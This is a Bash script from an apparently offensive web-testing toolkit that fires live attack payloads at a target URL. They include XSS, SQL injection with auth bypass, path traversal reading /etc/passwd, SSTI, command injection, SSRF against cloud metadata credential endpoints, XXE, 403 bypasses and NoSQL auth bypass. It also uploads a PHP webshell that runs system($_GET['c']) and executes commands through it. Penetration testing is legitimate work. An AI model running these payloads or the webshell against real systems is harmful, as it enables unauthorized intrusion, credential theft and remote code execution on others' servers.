#!/usr/bin/env bash
# Active non-destructive confirmation of web vulnerabilities across query/body/upload vectors.

set -uo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
source "$HERE/../lib/common.sh"

TARGET=""
RUN=""
PARAMS=""
DEEP=1
OUTBASE="$TOOLKIT_ROOT/output"
UPLOAD_URL=""
UPLOAD_FIELD=""
STAGES="xss sqli traversal ssti cmdi redirect ssrf crlf nosqli bypass403 xxe upload"

usage() {
  cat <<U
Usage: $(basename "$0") -t <url> [-p p1,p2] [--run <web-run-dir>] [--deep|--light] [--only <stages>] [-o outdir]
  -t, --target      target URL (query string seeds parameter list)
  -p, --params      comma-separated parameter names
  --run DIR         pull params and upload forms from a prior web run
  --only LIST       subset of stages (default: $STAGES)
  --deep            also run sqlmap and dalfox (default)
  --light           skip sqlmap and dalfox
  --upload-url U    multipart upload endpoint
  --upload-field F  file input field name (default: auto or 'file')
  -o, --out         output base dir
U
}

while [ $# -gt 0 ]; do
  case "$1" in
    -t|--target)     TARGET="$2"; shift 2 ;;
    -p|--params)     PARAMS="$2"; shift 2 ;;
    --run)           RUN="$2"; shift 2 ;;
    --only)          STAGES="${2//,/ }"; shift 2 ;;
    --deep)          DEEP=1; shift ;;
    --light|--quick|--fast) DEEP=0; shift ;;
    --upload-url)    UPLOAD_URL="$2"; shift 2 ;;
    --upload-field)  UPLOAD_FIELD="$2"; shift 2 ;;
    -o|--out)        OUTBASE="$2"; shift 2 ;;
    -h|--help)       usage; exit 0 ;;
    *)               err "unknown option: $1"; usage; exit 1 ;;
  esac
done

[ -n "$TARGET" ] || { err "need -t <url>"; usage; exit 1; }
need curl curl || exit 1
scope_notice "$TARGET"

HOST="$(host_of "$TARGET")"
URL="$(url_of "$TARGET")"
BASEURL="${URL%%\?*}"
OUT="$(make_outdir "$OUTBASE" "attack-$HOST")"
UA="$(rand_ua)"
CURL=(curl -sk --max-time 20 -A "$UA")
log "target $URL  |  output $OUT"
sum_init "$OUT" "Active attack: $HOST" "$URL"
stealth_note
warn "active testing: sending payloads to $HOST (in-scope only)"

declare -A SEEN
PLIST=()
addp() {
  [ -n "$1" ] || return
  case "$1" in *[!A-Za-z0-9_.-]*) return ;; esac
  [ -n "${SEEN[$1]:-}" ] && return
  SEEN[$1]=1
  PLIST+=("$1")
}

q="${URL#*\?}"
if [ "$q" != "$URL" ]; then
  IFS='&' read -r -a qp <<< "$q"
  for kv in "${qp[@]}"; do
    addp "${kv%%=*}"
  done
fi

if [ -n "$PARAMS" ]; then
  IFS=',' read -r -a up <<< "$PARAMS"
  for p in "${up[@]}"; do
    addp "$p"
  done
fi

if [ -n "$RUN" ] && [ -f "$RUN/params.txt" ]; then
  while read -r p; do
    addp "$p"
  done < "$RUN/params.txt"
fi

if [ ${#PLIST[@]} -eq 0 ]; then
  for p in id q search page name user file path url redirect q1 item cat; do
    addp "$p"
  done
fi
note "parameters under test (${#PLIST[@]}): ${PLIST[*]}"

section "Target fingerprint"
fp=$("${CURL[@]}" -o "$OUT/.fpb" -D "$OUT/.fph" "$URL" 2>/dev/null; cat "$OUT/.fph" "$OUT/.fpb" 2>/dev/null)
srv=$(grep -iE '^server:|^x-powered-by:|^x-aspnet-version:|^x-generator:' "$OUT/.fph" 2>/dev/null | tr -d '\r' | paste -sd' ' -)
rm -f "$OUT/.fph" "$OUT/.fpb"

TECH="unknown"
OSG="unknown"
DBG=""
case "$fp $URL" in
  *PHPSESSID*|*X-Powered-By:\ PHP*|*.php*|*PHP/*)      TECH="php"; DBG="mysql" ;;
  *ASP.NET*|*X-AspNet*|*IIS*|*.aspx*|*ASP.NET_SessionId*) TECH="aspnet"; OSG="windows"; DBG="mssql" ;;
  *JSESSIONID*|*Servlet*|*.jsp*|*Apache-Coyote*)      TECH="java" ;;
  *Express*|*X-Powered-By:\ Express*)                 TECH="node" ;;
  *Django*|*Werkzeug*|*gunicorn*|*WSGIServer*)        TECH="python" ;;
  *Phusion*|*mod_rails*|*Rails*)                      TECH="ruby" ;;
esac
case "$fp" in
  *Win64*|*Win32*|*IIS*|*Microsoft*)                      OSG="windows" ;;
  *Ubuntu*|*Debian*|*CentOS*|*Red\ Hat*|*Unix*|*Linux*)   OSG="linux" ;;
esac
note "fingerprint: tech=$TECH  os=$OSG  likely-db=${DBG:-unknown}  ${srv:+[$srv]}"

req()  { "${CURL[@]}" -o "$OUT/.resp" -w '%{http_code} %{time_total} %{size_download}' -G "$BASEURL" --data-urlencode "$1=$2" 2>/dev/null; }
reqr() { "${CURL[@]}" -o "$OUT/.resp" -w '%{http_code} %{time_total} %{size_download}' -G "$BASEURL" --data "$1=$2" 2>/dev/null; }
has_stage() { case " $STAGES " in *" $1 "*) return 0 ;; *) return 1 ;; esac; }

WAF_SIG='access denied|request (was )?(blocked|rejected|denied)|not acceptable|mod_?security|web application firewall|cloudflare|incapsula|imperva|sucuri|akamai|this request has been blocked|malicious'
blocked() {
  case "${1:-}" in 403|406|419|429|501|503) return 0 ;; esac
  grep -qiE "$WAF_SIG" "$OUT/.resp" 2>/dev/null
}

canon_db() {
  case "${1:-}" in
    mysql|mariadb)  echo MySQL ;;
    mssql|sqlserver) echo MSSQL ;;
    postgres*|pgsql) echo PostgreSQL ;;
    oracle)         echo Oracle ;;
    sqlite)         echo SQLite ;;
    *)              echo "" ;;
  esac
}

dbtime() {
  case "$1" in
    MySQL)      printf '%s\n' "1' AND SLEEP(3)-- -" "1'/**/AND/**/SLEEP(3)#" "1\" AND SLEEP(3)-- -" "1) AND SLEEP(3)-- -" ;;
    PostgreSQL) printf '%s\n' "1' AND 1=(SELECT 1 FROM PG_SLEEP(3))-- -" "1';SELECT pg_sleep(3)-- -" ;;
    MSSQL)      printf '%s\n' "1';WAITFOR DELAY '0:0:3'-- -" "1' WAITFOR DELAY '0:0:3'-- -" ;;
    Oracle)     printf '%s\n' "1' AND 1337=DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- -" ;;
  esac
}

# shellcheck disable=SC1091
source "$TOOLKIT_ROOT/lib/oob.sh" 2>/dev/null || true
OOB_ON=0
declare -A OOBMAP
XXE_TOK=""
if { has_stage ssrf || has_stage xxe; } && type oob_init >/dev/null 2>&1; then
  if oob_init "$OUT"; then
    OOB_ON=1
    case "$OOB_MODE" in
      interactsh) note "OOB collaborator: interactsh ($OOB_BASE)" ;;
      dns)        note "OOB collaborator: DNS ($OOB_BASE)" ;;
      http)       note "OOB collaborator: HTTP ($OOB_BASE)" ;;
    esac
  fi
fi

CONF="$OUT/confirmed.txt"
: > "$CONF"

for p in "${PLIST[@]}"; do
  section "param: $p"
  base=$(req "$p" "qbaseline$$")
  bsize="${base##* }"
  bsize="${bsize%% *}"

  if has_stage xss; then
    can="qx${RANDOM}z"
    xdet=0
    for xv in \
      "${can}\"><svg onload=1>" \
      "${can}'><svg onload=1>" \
      "\"><img src=x onerror=1>${can}" \
      "';alert(${can})//" \
      "\" autofocus onfocus=alert(${can}) x=\""
    do
      req "$p" "$xv" >/dev/null
      if grep -qF "$xv" "$OUT/.resp" 2>/dev/null; then
        high -t a03-xss "CONFIRMED reflected XSS: param '$p' reflects breakout payload unencoded (${xv:0:22})"
        echo "XSS  $p" >> "$CONF"
        xdet=1
        break
      fi
    done

    if [ "$xdet" = 0 ]; then
      code=$(req "$p" "<script>${can}</script>")
      code="${code%% *}"
      if blocked "$code"; then
        for xe in "<ScRiPt>${can}</sCrIpT>" "<svg/onload=alert(${can})>" "<img/src/onerror=alert(${can})>" "<svg%0aonload=alert(${can})>"; do
          case "$xe" in
            *%*) reqr "$p" "$xe" >/dev/null ;;
            *)   req "$p" "$xe" >/dev/null ;;
          esac
          if grep -qiF "$xe" "$OUT/.resp" 2>/dev/null; then
            high -t a03-xss "CONFIRMED reflected XSS via WAF-evasion: param '$p' (${xe:0:18})"
            echo "XSS-evasion  $p" >> "$CONF"
            xdet=1
            break
          fi
        done
        [ "$xdet" = 0 ] && note "param '$p': XSS markup filtered/blocked by WAF"
      fi
    fi
  fi

  if has_stage sqli; then
    sqli_hit=0
    dbms=""
    req "$p" "qsqli'\"\`)-- -" >/dev/null
    if   grep -qiE "SQL syntax.*MySQL|valid MySQL result|mysqli?|MariaDB|You have an error in your SQL" "$OUT/.resp" 2>/dev/null; then dbms="MySQL"
    elif grep -qiE "PostgreSQL|pg_query|PG::|syntax error at or near|psql:|invalid input syntax" "$OUT/.resp" 2>/dev/null; then dbms="PostgreSQL"
    elif grep -qiE "Microsoft OLE DB|Microsoft SQL|SQL Server|Incorrect syntax near|Unclosed quotation mark|System\.Data\.SqlClient|SQLServerException" "$OUT/.resp" 2>/dev/null; then dbms="MSSQL"
    elif grep -qiE "ORA-[0-9]{4,}|Oracle error|PLS-[0-9]|quoted string not properly terminated" "$OUT/.resp" 2>/dev/null; then dbms="Oracle"
    elif grep -qiE "SQLite|sqlite3|SQLITE_ERROR|unrecognized token" "$OUT/.resp" 2>/dev/null; then dbms="SQLite"
    elif grep -qiE "SQLSTATE|ODBC|JDBC|SqlException|DB2 SQL error" "$OUT/.resp" 2>/dev/null; then dbms="SQL(generic)"
    fi

    if [ -n "$dbms" ]; then
      high -t a03-sqli "CONFIRMED SQL injection (error-based, $dbms): param '$p' leaks $dbms error"
      echo "SQLI-error  $p ($dbms)" >> "$CONF"
      sqli_hit=1
    else
      t=$(req "$p" "1' AND '1'='1"); ts="${t##* }"
      f=$(req "$p" "1' AND '1'='2"); fs="${f##* }"
      if [ -n "$ts" ] && [ -n "$fs" ] && [ "$ts" != "$fs" ]; then
        issue -t a03-sqli "possible boolean-based SQLi: param '$p' TRUE/FALSE differ ($ts vs $fs bytes)"
        echo "SQLI-bool?  $p" >> "$CONF"
        sqli_hit=2
      fi
    fi

    if [ "$sqli_hit" = 0 ]; then
      order="MySQL PostgreSQL MSSQL Oracle"
      pri="$(canon_db "$DBG")"
      [ -n "$pri" ] && order="$pri $order"
      seen=" "
      for db in $order; do
        case "$seen" in *" $db "*) continue ;; esac
        seen="$seen$db "
        while IFS= read -r tp; do
          [ -n "$tp" ] || continue
          d=$(req "$p" "$tp"); dt="${d#* }"; dt="${dt%% *}"
          awk "BEGIN{exit !(${dt:-0}+0 >= 2.8)}" 2>/dev/null || continue
          d2=$(req "$p" "$tp"); dt2="${d2#* }"; dt2="${dt2%% *}"
          awk "BEGIN{exit !(${dt2:-0}+0 >= 2.8)}" 2>/dev/null || continue
          dbms="$db"
          high -t a03-sqli "CONFIRMED time-based blind SQLi ($db): param '$p' delayed ~3s twice"
          echo "SQLI-time  $p ($db)" >> "$CONF"
          sqli_hit=3
          break
        done < <(dbtime "$db")
        [ "$sqli_hit" = 3 ] && break
      done
    fi

    if [ "$sqli_hit" != 0 ]; then
      cols=0
      for n in 1 2 3 4 5 6 7 8 9 10 12 16 20; do
        req "$p" "1' ORDER BY ${n}-- -" >/dev/null
        if grep -qiE "unknown column|order by|out of range|column number|ORA-01785|position .* is not in select list" "$OUT/.resp" 2>/dev/null; then
          cols=$((n - 1))
          break
        fi
      done
      [ "$cols" -gt 0 ] && note "SQLi column count ~ $cols${dbms:+ ($dbms)}"
      note "SQLi next: sqlmap -u '$URL' -p $p${dbms:+ --dbms=${dbms%% *}} --batch --banner --current-db"
    fi
  fi

  if has_stage traversal; then
    tdet=0
    for tv in \
      "../../../../../../etc/passwd" \
      "....//....//....//....//etc/passwd" \
      "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd" \
      "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd" \
      "..%252f..%252f..%252fetc%252fpasswd" \
      "/etc/passwd" \
      "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd"
    do
      case "$tv" in
        *%*) reqr "$p" "$tv" >/dev/null ;;
        *)   req "$p" "$tv" >/dev/null ;;
      esac
      if grep -qE "root:.*:0:0:" "$OUT/.resp" 2>/dev/null; then
        high -t a01-traversal "CONFIRMED path traversal / LFI: param '$p' returned /etc/passwd (${tv:0:22})"
        echo "LFI  $p" >> "$CONF"
        tdet=1
        break
      fi
    done

    if [ "$tdet" = 0 ]; then
      reqr "$p" "..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini" >/dev/null
      if grep -qiE "\[(fonts|extensions|mci extensions)\]|16-bit app support" "$OUT/.resp" 2>/dev/null; then
        high -t a01-traversal "CONFIRMED path traversal: param '$p' returned Windows win.ini"
        echo "LFI-win  $p" >> "$CONF"
        tdet=1
      fi
    fi

    if [ "$tdet" = 0 ]; then
      reqr "$p" "php://filter/convert.base64-encode/resource=index" >/dev/null
      for b in $(grep -oE '[A-Za-z0-9+/]{40,}={0,2}' "$OUT/.resp" 2>/dev/null | head -3); do
        if printf '%s' "$b" | base64 -d 2>/dev/null | grep -qiE "<\?php|\\\$_(GET|POST|REQUEST|SERVER)|include\(|require\("; then
          high -t a01-traversal "CONFIRMED LFI via php://filter: param '$p' disclosed base64 PHP source"
          echo "LFI-phpfilter  $p" >> "$CONF"
          break
        fi
      done
    fi
  fi

  if has_stage ssti; then
    for pay in '{{7*7}}' '${7*7}' '#{7*7}' '*{7*7}' '<%= 7*7 %>' '@(7*7)' '${{7*7}}' "{{7*'7'}}" '#{ 7 * 7 }' '{{ 7*7 }}'; do
      req "$p" "qsA${pay}qsB" >/dev/null
      if grep -q "qsA49qsB" "$OUT/.resp" 2>/dev/null; then
        high -t a03-ssti "CONFIRMED SSTI: param '$p' evaluated $pay to 49"
        echo "SSTI  $p" >> "$CONF"
        break
      fi
      if grep -q "qsA7777777qsB" "$OUT/.resp" 2>/dev/null; then
        high -t a03-ssti "CONFIRMED SSTI (Jinja2/Twig): param '$p' evaluated ${pay}"
        echo "SSTI  $p" >> "$CONF"
        break
      fi
    done
  fi

  if has_stage cmdi; then
    cdet=0
    for inj in ';id' '|id' '&&id' '%0aid' '`id`' '$(id)' ';${IFS}id' "'||id;'" '|id%23' '%26%26id'; do
      case "$inj" in
        *%*) reqr "$p" "qci${inj}" >/dev/null ;;
        *)   req "$p" "qci${inj}" >/dev/null ;;
      esac
      if grep -qE "uid=[0-9]+\(.*\) gid=[0-9]+\(" "$OUT/.resp" 2>/dev/null; then
        crit -t a03-cmdi "CONFIRMED OS command injection: param '$p' executed 'id' ('${inj}')"
        echo "CMDI  $p" >> "$CONF"
        cdet=1
        break
      fi
    done

    if [ "$cdet" = 0 ]; then
      for tsep in '$(sleep 3)' ';sleep 3' '|sleep 3' '`sleep 3`' '&&sleep 3'; do
        tb=$(req "$p" "qci${tsep}"); tt="${tb#* }"; tt="${tt%% *}"
        awk "BEGIN{exit !(${tt:-0}+0 >= 2.8)}" 2>/dev/null || continue
        tb2=$(req "$p" "qci${tsep}"); tt2="${tb2#* }"; tt2="${tt2%% *}"
        if awk "BEGIN{exit !(${tt2:-0}+0 >= 2.8)}" 2>/dev/null; then
          high -t a03-cmdi "CONFIRMED blind OS command injection (time-based): param '$p' delayed ~3s twice ('${tsep}')"
          echo "CMDI-time  $p" >> "$CONF"
          break
        fi
      done
    fi
  fi

  if has_stage redirect; then
    loc=$("${CURL[@]}" -o /dev/null -D - -G "$BASEURL" --data-urlencode "$p=https://evilqmz.example.com/" 2>/dev/null | grep -i '^location:' | tr -d '\r')
    case "$loc" in
      *evilqmz.example.com*)
        issue -t a01-open-redirect "CONFIRMED open redirect: param '$p' -> $loc"
        echo "REDIRECT  $p" >> "$CONF"
        ;;
    esac
  fi

  if has_stage ssrf; then
    for ssrfu in \
      "http://169.254.169.254/latest/meta-data/" \
      "http://169.254.169.254/latest/meta-data/iam/security-credentials/" \
      "http://[::ffff:169.254.169.254]/latest/meta-data/" \
      "http://2852039166/latest/meta-data/" \
      "http://0xA9FEA9FE/latest/meta-data/" \
      "http://metadata.google.internal/computeMetadata/v1/instance/" \
      "http://169.254.169.254/metadata/instance?api-version=2021-02-01" \
      "http://100.100.100.200/latest/meta-data/" \
      "http://127.0.0.1/" \
      "http://localhost/"
    do
      req "$p" "$ssrfu" >/dev/null
      # Match response metadata tokens rather than path strings to avoid reflection false positives.
      if grep -qiE "ami-launch-index|ami-id|instance-action|AccessKeyId|SecretAccessKey|\"Code\"[[:space:]]*:[[:space:]]*\"Success\"|instance-identity|computeMetadata|\"compute\"|owner-id|hostname .* internal" "$OUT/.resp" 2>/dev/null; then
        crit -t a10-ssrf "CONFIRMED SSRF: param '$p' fetched internal/cloud metadata ($ssrfu)"
        echo "SSRF  $p" >> "$CONF"
        break
      fi
    done

    if [ "$OOB_ON" = 1 ]; then
      otok="oob$RANDOM$RANDOM"
      OOBMAP[$otok]="$p"
      req "$p" "$(oob_url "$otok")" >/dev/null
      reqr "$p" "$(oob_url "$otok")" >/dev/null
    fi
  fi

  if has_stage crlf; then
    mark="qcrlf${RANDOM}"
    hdrs=$("${CURL[@]}" -o /dev/null -D - -G "$BASEURL" --data-urlencode "$p=x%0d%0aX-Injected: ${mark}" 2>/dev/null | tr -d '\r')
    if printf '%s' "$hdrs" | grep -qi "^X-Injected: ${mark}"; then
      high -t a03-crlf "CONFIRMED CRLF / header injection: param '$p' injected response header"
      echo "CRLF  $p" >> "$CONF"
    fi
  fi

  if has_stage nosqli; then
    req "$p" "' || '1'=='1" >/dev/null
    if grep -qiE "MongoError|CastError|\\\$where|BadValue|E11000|cannot use \\\$" "$OUT/.resp" 2>/dev/null; then
      high -t a03-nosqli "CONFIRMED NoSQL injection: param '$p' triggered MongoDB/NoSQL error"
      echo "NOSQLI  $p" >> "$CONF"
    else
      t=$(req "$p" "[\$ne]=qbaseline$$"); ts="${t##* }"
      if [ -n "$ts" ] && [ "$ts" != "$bsize" ]; then
        issue -t a03-nosqli "possible NoSQL operator injection: param '$p' differs on [\$ne] ($ts vs $bsize bytes)"
        echo "NOSQLI?  $p" >> "$CONF"
      fi
    fi
  fi
  jitter
done
rm -f "$OUT/.resp"

if has_stage nosqli; then
  section "NoSQL auth-bypass (JSON)"
  njson='Content-Type: application/json'
  norm=$("${CURL[@]}" -o /dev/null -w '%{http_code} %{size_download}' -X POST -H "$njson" --data "{\"username\":\"qnx$$\",\"password\":\"qnx$$\"}" "$URL" 2>/dev/null)
  inj=$("${CURL[@]}" -o "$OUT/.nj" -w '%{http_code} %{size_download}' -X POST -H "$njson" --data '{"username":{"$ne":null},"password":{"$ne":null}}' "$URL" 2>/dev/null)
  ncode="${norm%% *}"
  icode="${inj%% *}"
  if printf '%s' "$icode" | grep -qE '^(200|201|302)$' && [ "$icode" != "$ncode" ]; then
    high -t a03-nosqli "CONFIRMED NoSQL auth bypass: JSON {\$ne:null} returned $icode vs $ncode at $URL"
    echo "NOSQLI-auth  $URL" >> "$CONF"
  elif grep -qiE "MongoError|CastError|\\\$where|BadValue|E11000|cannot use \\\$|\\\$ne" "$OUT/.nj" 2>/dev/null; then
    high -t a03-nosqli "CONFIRMED NoSQL injection: JSON operator error at $URL"
    echo "NOSQLI-json  $URL" >> "$CONF"
  else
    note "no JSON NoSQL auth-bypass differential at $URL"
  fi
  rm -f "$OUT/.nj"
fi

if has_stage sqli; then
  section "SQL injection (JSON body)"
  jnjson='Content-Type: application/json'
  jsqlerr="sql syntax|unclosed quotation|you have an error in your sql|warning: (mysqli|pg_)|odbc|sqlite3|ORA-[0-9]|syntax error at or near|SQLSTATE|microsoft ole db|SequelizeDatabaseError|SQLITE_ERROR|sql\.js"
  jhit=0
  for fields in "email password" "username password" "user pass" "login password" "user password" "name password"; do
    uf="${fields%% *}"
    pf="${fields##* }"
    nb=$("${CURL[@]}" -o /dev/null -w '%{http_code}' -X POST -H "$jnjson" --data "{\"$uf\":\"qnx$$@x.io\",\"$pf\":\"qnx$$\"}" "$URL" 2>/dev/null)
    [ "$nb" = 404 ] && continue

    "${CURL[@]}" -o "$OUT/.je" -w '%{http_code}' -X POST -H "$jnjson" --data "{\"$uf\":\"x'\",\"$pf\":\"x\"}" "$URL" >/dev/null 2>&1
    if grep -qiE "$jsqlerr" "$OUT/.je" 2>/dev/null; then
      high -t a03-sqli "CONFIRMED SQL injection (error-based, JSON '$uf') at $URL"
      echo "SQLI-json-error  $URL" >> "$CONF"
      jhit=1
      break
    fi

    for inj in "' OR 1=1-- -" "' OR '1'='1" "admin'-- -" "') OR ('1'='1" "' OR 1=1#"; do
      ab=$("${CURL[@]}" -o "$OUT/.ja" -w '%{http_code}' -X POST -H "$jnjson" --data "{\"$uf\":\"$inj\",\"$pf\":\"x\"}" "$URL" 2>/dev/null)
      if printf '%s' "$ab" | grep -qE '^(200|201|302)$' && [ "$ab" != "$nb" ] \
        && grep -qiE '"?(token|authentication|bearer|jwt|access_token|sessionid|"success")' "$OUT/.ja" 2>/dev/null; then
        high -t a03-sqli "CONFIRMED SQLi auth-bypass (JSON '$uf'): [$inj] returned $ab vs $nb at $URL"
        echo "SQLI-json-auth  $URL" >> "$CONF"
        jhit=1
        break
      fi
    done
    [ "$jhit" = 1 ] && break
  done
  [ "$jhit" = 0 ] && note "no JSON-body SQLi at $URL"
  rm -f "$OUT/.je" "$OUT/.ja"
fi

if has_stage bypass403; then
  section "403/401 bypass"
  base403=$("${CURL[@]}" -o /dev/null -w '%{http_code}' "$URL")
  if [ "$base403" = 401 ] || [ "$base403" = 403 ]; then
    note "baseline $URL -> $base403; trying path/header bypasses"
    bpath="${URL#*://*/}"
    tried=0
    for variant in "$URL/" "$URL/." "$URL//" "$URL/%2e/" "$URL/..;/" "$URL%20" "$URL%09" "$URL?" "$URL#"; do
      c=$("${CURL[@]}" -o /dev/null -w '%{http_code}' "$variant" 2>/dev/null)
      if [ "$c" = 200 ]; then
        high -t a01-403bypass "CONFIRMED 403 bypass (path): $variant -> 200 (was $base403)"
        echo "BYPASS403  $variant" >> "$CONF"
        tried=1
        break
      fi
    done
    if [ "$tried" = 0 ]; then
      for H in "X-Original-URL: /$bpath" "X-Rewrite-URL: /$bpath" "X-Forwarded-For: 127.0.0.1" "X-Custom-IP-Authorization: 127.0.0.1" "X-Forwarded-Host: localhost"; do
        c=$("${CURL[@]}" -o /dev/null -w '%{http_code}' -H "$H" "$URL" 2>/dev/null)
        if [ "$c" = 200 ]; then
          high -t a01-403bypass "CONFIRMED 403 bypass (header): '$H' -> 200 (was $base403)"
          echo "BYPASS403  $H" >> "$CONF"
          break
        fi
      done
    fi
  else
    note "$URL is $base403 (not 401/403)"
  fi
fi

if has_stage xxe; then
  section "XXE"
  xmark="qxxe${RANDOM}"
  for tgt in "file:///etc/passwd" "file:///etc/hostname"; do
    xml="<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY ${xmark} SYSTEM \"${tgt}\">]><r>&${xmark};</r>"
    xresp=$("${CURL[@]}" -X POST -H "Content-Type: application/xml" --data "$xml" "$URL" 2>/dev/null)
    if printf '%s' "$xresp" | grep -qiE "root:.*:0:0:"; then
      high -t a03-xxe "CONFIRMED XXE: endpoint returned /etc/passwd"
      echo "XXE  $URL" >> "$CONF"
      break
    fi
    hn=$(hostname 2>/dev/null)
    if [ -n "$hn" ] && printf '%s' "$xresp" | grep -qF "$hn"; then
      high -t a03-xxe "CONFIRMED XXE: endpoint returned /etc/hostname"
      echo "XXE  $URL" >> "$CONF"
      break
    fi
  done

  if [ "${OOB_ON:-0}" = 1 ]; then
    XXE_TOK="xxe${RANDOM}${RANDOM}"
    xoob="$(oob_url "$XXE_TOK")"
    oobxml="<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % x SYSTEM \"$xoob\"> %x;]><r>1</r>"
    "${CURL[@]}" -X POST -H "Content-Type: application/xml" --data "$oobxml" "$URL" >/dev/null 2>&1
    oobxml2="<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"$xoob\">]><r>&x;</r>"
    "${CURL[@]}" -X POST -H "Content-Type: application/xml" --data "$oobxml2" "$URL" >/dev/null 2>&1
  fi
fi

if [ "${OOB_ON:-0}" = 1 ]; then
  sleep 4
  for tok in "${!OOBMAP[@]}"; do
    if oob_seen "$tok"; then
      crit -t a10-ssrf "CONFIRMED blind SSRF: param '${OOBMAP[$tok]}' triggered OOB callback ($OOB_MODE: $OOB_BASE)"
      echo "SSRF-oob  ${OOBMAP[$tok]}" >> "$CONF"
    fi
  done
  if [ -n "$XXE_TOK" ] && oob_seen "$XXE_TOK"; then
    crit -t a03-xxe "CONFIRMED blind XXE: XML parser made OOB callback ($OOB_MODE: $OOB_BASE)"
    echo "XXE-oob  $URL" >> "$CONF"
  fi
  oob_shutdown
fi

if has_stage upload; then
  uurl="$UPLOAD_URL"
  ufield="$UPLOAD_FIELD"
  if [ -z "$uurl" ] && [ -n "$RUN" ] && [ -f "$RUN/index.html" ]; then
    if grep -oiE '<form[^>]*multipart/form-data[^>]*>' "$RUN/index.html" >/dev/null 2>&1; then
      act=$(grep -oiE '<form[^>]*action="[^"]*"[^>]*>' "$RUN/index.html" | grep -i multipart | head -1 | grep -oiE 'action="[^"]*"' | sed 's/.*action="//;s/".*//')
      ufield=${ufield:-$(grep -oiE '<input[^>]*type="file"[^>]*>' "$RUN/index.html" | head -1 | grep -oiE 'name="[^"]+"' | sed 's/name="//;s/"$//')}
      case "$act" in
        http*)  uurl="$act" ;;
        /*)     uurl="${URL%%://*}://$HOST$act" ;;
        ''|'#') uurl="$URL" ;;
        *)      uurl="${URL%/}/$act" ;;
      esac
    fi
  fi
  ufield=${ufield:-file}

  if [ -n "$uurl" ]; then
    section "File upload -> webshell"
    note "testing upload endpoint $uurl (field '$ufield')"
    marker="qup${RANDOM}${RANDOM}"
    shell="$OUT/.sh.php"
    printf '<?php echo "%s"; if(isset($_GET["c"])){system($_GET["c"]);} ?>' "$marker" > "$shell"
    updone=0

    for fn in shell.php shell.phtml shell.php5 shell.phar shell.pHp shell.php.jpg shell.jpg.php; do
      for ct in application/x-php image/jpeg application/octet-stream; do
        "${CURL[@]}" -o "$OUT/.upresp" -w '%{http_code}' -F "${ufield}=@$shell;filename=$fn;type=$ct" "$uurl" >/dev/null 2>&1
        for dir in "" uploads/ upload/ files/ file/ images/ img/ media/ assets/ tmp/ data/ public/ static/; do
          loc="${URL%/}/${dir}${fn}"
          b=$("${CURL[@]}" "$loc" 2>/dev/null)
          printf '%s' "$b" | grep -qF "$marker" || continue
          rce=$("${CURL[@]}" "${loc}?c=id" 2>/dev/null)
          if printf '%s' "$rce" | grep -qE "uid=[0-9]+\("; then
            crit -t a05-upload "CONFIRMED unrestricted file upload -> RCE: '$fn' executes at $loc"
            echo "UPLOAD-RCE  $loc" >> "$CONF"
          else
            high -t a05-upload "unrestricted file upload: '$fn' served at $loc"
            echo "UPLOAD  $loc" >> "$CONF"
          fi
          updone=1
          break 3
        done
      done
    done
    [ "$updone" = 0 ] && note "no uploaded shell found executable at common paths"
    rm -f "$shell" "$OUT/.upresp"
  else
    note "no multipart upload form found; pass --upload-url to test uploads"
  fi
fi

if [ -n "$RUN" ] && [ -f "$RUN/forms.txt" ]; then
  section "CSRF PoC"
  if python3 -I "$TOOLKIT_ROOT/lib/csrf_poc.py" "$RUN" "$OUT/csrf_pocs" 2>/dev/null && [ -d "$OUT/csrf_pocs" ]; then
    note "CSRF PoC HTML written to csrf_pocs/"
  fi
fi

if [ "$DEEP" = 1 ]; then
  if has_stage sqli && need sqlmap sqlmap; then
    section "sqlmap (enumerate only)"
    sqlmap -u "$URL" --batch --level=2 --risk=1 --smart --random-agent \
      --answers="follow=N" --flush-session -o --output-dir="$OUT/sqlmap" 2>/dev/null | tail -25
    grep -qiE "is vulnerable|parameter .* is vulnerable|injectable" "$OUT/sqlmap"/*/log 2>/dev/null \
      && high -t a03-sqli "sqlmap confirmed injectable parameter(s) (sqlmap/)"
  fi
  if has_stage xss && have dalfox; then
    section "dalfox (XSS)"
    dalfox url "$URL" --no-color --silence -o "$OUT/dalfox.txt" 2>/dev/null || true
    if [ -s "$OUT/dalfox.txt" ]; then
      if grep -qiE '\[POC\]|\[V\]' "$OUT/dalfox.txt"; then
        high -t a03-xss "dalfox found XSS proof(s) (dalfox.txt)"
      else
        note "dalfox finished (dalfox.txt)"
      fi
    fi
  fi
fi

if [ -s "$CONF" ]; then
  ok "confirmed/candidate issues -> $CONF"
else
  note "no issues confirmed on tested parameters"
fi

section "done"
sum_finalize
ok "READ THIS FIRST -> $OUT/SUMMARY.md"
